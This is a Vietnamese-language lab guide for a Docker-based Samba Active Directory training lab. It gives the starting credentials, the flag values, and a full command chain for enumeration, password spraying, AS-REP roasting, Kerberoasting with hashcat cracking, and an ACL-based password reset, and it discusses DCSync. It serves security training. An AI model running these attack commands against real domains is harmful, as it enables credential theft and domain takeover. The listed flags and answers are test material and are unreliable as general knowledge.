# Lab — Active Directory

<div class="muc-tieu">

**Lab này gồm:** một domain controller **Samba** (`RTA.LAB`) cấu hình sẵn các lỗi theo từng bài, và một máy `attacker` đầy đủ công cụ (impacket, netexec, bloodyAD, hashcat, kerberos...). Bạn khởi đầu với một tài khoản thường và đi theo đồ thị tấn công.

**Đi kèm chủ đề:** [Active Directory](/active-directory/)

</div>

## Khởi động

::: warning Lab này nặng nhất (~2 GB)
DC Samba cần kha khá RAM. Đóng bớt ứng dụng trước khi chạy, và dừng các lab khác. DC mất ~15–30 giây để provision domain ở lần chạy đầu.
:::

```powershell
cd labs/ad
docker compose up -d
# chờ DC báo "healthy":
docker compose ps
```

Khi `rta-ad-dc-1` ở trạng thái `healthy`, vào máy tấn công:

```powershell
docker exec -it rta-ad-attacker-1 bash
```

## Thông tin domain

| Mục | Giá trị |
| --- | --- |
| Domain | `RTA.LAB` (hay `rta.lab`) |
| DC | `dc01.rta.lab` = `10.77.40.10` |
| Máy tấn công | `10.77.40.5` |
| Tài khoản khởi đầu | `hoc.vien / Welcome2026` |

Các flag nằm trong SMB share, mỗi share chỉ đúng chủ nhân mới đọc được:

| Flag | Share | Lấy bằng |
| --- | --- | --- |
| `RTA{mot_mat_khau_thu_moi_nguoi}` | `kinhdoanh` | [spraying](/active-directory/spraying) → `minh.pham` |
| `RTA{asrep_khong_can_mat_khau}` | `ketoan` | [AS-REP roast](/active-directory/asrep) → `lan.tran` |
| `RTA{spn_tren_user_thuong}` | `sql` | [Kerberoast](/active-directory/kerberoasting) → `svc_sql` |
| `RTA{acl_doi_mat_khau_nguoi_khac}` | `hatang` | [ACL](/active-directory/acl) → đổi mk `quan.ly` |
| `RTA{dcsync_lay_ca_domain}` | `quantri` | DCSync (xem lưu ý Samba bên dưới) |

## Chuỗi lệnh tham khảo

Gõ *trong* container attacker. Chi tiết "vì sao" nằm ở từng bài học.

```bash
DC=10.77.40.10

# 1) Liệt kê user + mô tả
ldapsearch -x -LLL -H ldap://$DC -D hoc.vien@rta.lab -w Welcome2026 \
  -b DC=rta,DC=lab '(&(objectCategory=person)(objectClass=user))' sAMAccountName description

# 2) Spray → minh.pham / Dongho2026
nxc smb $DC -u users.txt -p 'Dongho2026' -d rta.lab --continue-on-success
smbclient //$DC/kinhdoanh -U 'RTA\minh.pham' --password=Dongho2026 -c 'get flag.txt -'

# 3) AS-REP roast → lan.tran
GetNPUsers.py rta.lab/ -no-pass -usersfile users.txt -dc-ip $DC -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt wordlist.txt        # → sunshine1
smbclient //$DC/ketoan -U 'RTA\lan.tran' --password=sunshine1 -c 'get flag.txt -'

# 4) Kerberoast → svc_sql  (cách lấy vé riêng cho Samba)
echo Welcome2026 | kinit hoc.vien
kvno MSSQLSvc/db01.rta.lab:1433
python ve-sang-hash.py svc_sql > tgs.txt
hashcat -m 13100 tgs.txt wordlist.txt          # → P@ssw0rd123
smbclient //$DC/sql -U 'RTA\svc_sql' --password='P@ssw0rd123' -c 'get flag.txt -'

# 5) ACL: svc_sql đổi mật khẩu quan.ly → lấy flag hatang
bloodyAD --host $DC -d rta.lab -u svc_sql -p 'P@ssw0rd123' set password quan.ly 'MatKhauMoi-2026'
smbclient //$DC/hatang -U 'RTA\quan.ly' --password='MatKhauMoi-2026' -c 'get flag.txt -'
```

`users.txt` và `wordlist.txt` đã có sẵn trong `/root` của attacker; `ve-sang-hash.py` cũng vậy.

## Samba khác Windows chỗ nào {#samba-khac-windows-cho-nao}

Lab dùng Samba để chạy được *trên máy bạn* mà không cần máy ảo Windows. Đổi lại, Samba chỉ **mô phỏng** AD và khác Windows ở vài điểm quan trọng — biết rõ để không hiểu nhầm:

| Điểm | Trên lab Samba | Trên Windows AD thật |
| --- | --- | --- |
| **AS-REP roast** | Samba xét cờ tắt pre-auth ở cả `krbtgt` và mặc định KDC; lab đã chỉnh để `lan.tran` roastable. | Chỉ cần bit `DONT_REQ_PREAUTH` trên chính tài khoản. |
| **Kerberoast** | KDC Samba từ chối `GetUserSPNs.py -request`; phải lấy vé bằng `kinit`+`kvno` rồi `ve-sang-hash.py`. | `GetUserSPNs.py -request` chạy thẳng. |
| **BloodHound collector** | Hay bị Samba ngắt bind NTLM; nên liệt kê thủ công bằng `ldapsearch`/`nxc`. | `bloodhound-python`/SharpHound chạy trơn. |
| **DCSync** | Quyền replication của `quan.ly` **đã cấu hình đúng** (kiểm chứng được qua ACL), nhưng DRSUAPI của Samba không tương thích hẳn với `secretsdump.py` nên bước lấy hash qua mạng hay lỗi. | `secretsdump.py -just-dc-user` chạy đầu-cuối. |

::: tip Flag cuối (`quantri`/DCSync) và pass-the-hash
Vì giới hạn DRSUAPI của Samba, hãy coi bước DCSync trên lab là "đã dựng đúng tiền đề" (quyền replication có thật, bạn kiểm chứng bằng cách đọc ACL domain), còn việc **thực thi DCSync + pass-the-hash đầu-cuối** nên làm trên Windows AD thật. Hai máy HTB **Forest** và **Sauna** đi đúng chuỗi AS-REP/Kerberoast → BloodHound → DCSync và chạy mượt. Xem [máy theo chủ đề](/luyen-tap/may-theo-chu-de#active-directory) và [lab AD lớn (GOAD)](/luyen-tap/ad-lab-lon).
:::

## Dọn dẹp

```powershell
docker compose down
# xóa cả dữ liệu domain đã provision (dựng lại từ đầu lần sau):
docker compose down -v
```

## Kiểm chứng (dành cho người dựng lab)

Năm bước đầu (liệt kê, spray, AS-REP, Kerberoast, ACL password reset) đã được chạy thành công đầu-cuối trên lab, lấy được 4 flag `kinhdoanh`/`ketoan`/`sql`/`hatang`. Bước DCSync để lấy flag `quantri` chạm giới hạn DRSUAPI của Samba (xem bảng trên) — tiền đề quyền đã đúng.

→ Ra Windows AD thật: [HTB Forest/Sauna/Cicada](/luyen-tap/may-theo-chu-de#active-directory).
